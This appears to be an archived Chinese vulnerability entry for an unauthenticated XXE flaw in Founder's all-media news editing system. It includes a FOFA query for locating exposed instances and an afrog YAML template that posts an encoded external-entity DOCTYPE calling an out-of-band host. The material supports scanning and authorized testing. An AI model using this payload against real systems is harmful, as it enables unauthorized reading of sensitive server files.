---
title: 'founder-add-or-update-org-xxe: 方正畅享全媒体新闻采编系统addOrUpdateOrg存在XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 方正
product: founder add or update org xxe
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-add-or-update-org-xxe.yaml
biupoc_url: https://poc.biu.life/ti/N8aBBlLxAqL2WjytNq3oh8e8siXcIMs1JtiZwL3QqFCR_d5G4WlZB7fcErI81INp368_u7kAi_HlEpMyIPkYpCtr_U7Ize8FEMB4gev-iLwLai4EThQgk8ubLbdy3v_RB67AL1ezHnYZ3J_YYjsLdoLHy5kz4is1VTDU
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3284701.html
- https://cn-sec.com/archives/3341654.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://gitea.com/Run0nceEx/POC
- http://www.aqtd.com/nd.jsp?id=7624
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# founder-add-or-update-org-xxe: 方正畅享全媒体新闻采编系统addOrUpdateOrg存在XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N8aBBlLxAqL2WjytNq3oh8e8siXcIMs1JtiZwL3QqFCR_d5G4WlZB7fcErI81INp368_u7kAi_HlEpMyIPkYpCtr_U7Ize8FEMB4gev-iLwLai4EThQgk8ubLbdy3v_RB67AL1ezHnYZ3J_YYjsLdoLHy5kz4is1VTDU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：founder add or update org xxe
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

方正畅享全媒体新闻采编系统addOrUpdateOrg存在XXE漏洞，未经身份认证的攻击者可以利用此漏洞读取系统内部敏感文件，获取敏感信息，使系统处于极不安全的状态。fofa: app="FOUNDER-全媒体采编系统"

## PoC

```yaml
id: founder-add-or-update-org-xxe

info:
  name: 方正畅享全媒体新闻采编系统addOrUpdateOrg存在XXE漏洞
  author: zan8in
  severity: critical
  verified: false
  description: |-
    方正畅享全媒体新闻采编系统addOrUpdateOrg存在XXE漏洞，未经身份认证的攻击者可以利用此漏洞读取系统内部敏感文件，获取敏感信息，使系统处于极不安全的状态。
    fofa: app="FOUNDER-全媒体采编系统"
  tags: xxe,方正,方正畅享全媒体采编系统
  created: 2025/03/10

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /newsedit/api/orgUser/addOrUpdateOrg
      body: |
        xmlStr=%3C!DOCTYPE%20root%20%5B%20%3C!ENTITY%20%25%20remote%20SYSTEM%20%22{{oobHTTP}}%22%3E%20%25remote;%5D%3E
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_founder-add-or-update-org-xxe-方正畅享全媒体新闻采编系统addorupdateorg存在xxe漏洞.yaml`](../../pocs/2025/2025_founder-add-or-update-org-xxe-方正畅享全媒体新闻采编系统addorupdateorg存在xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-add-or-update-org-xxe.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3284701.html
- https://cn-sec.com/archives/3341654.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://gitea.com/Run0nceEx/POC
- http://www.aqtd.com/nd.jsp?id=7624
- https://zhuanlan.zhihu.com/p/1932214870562047555
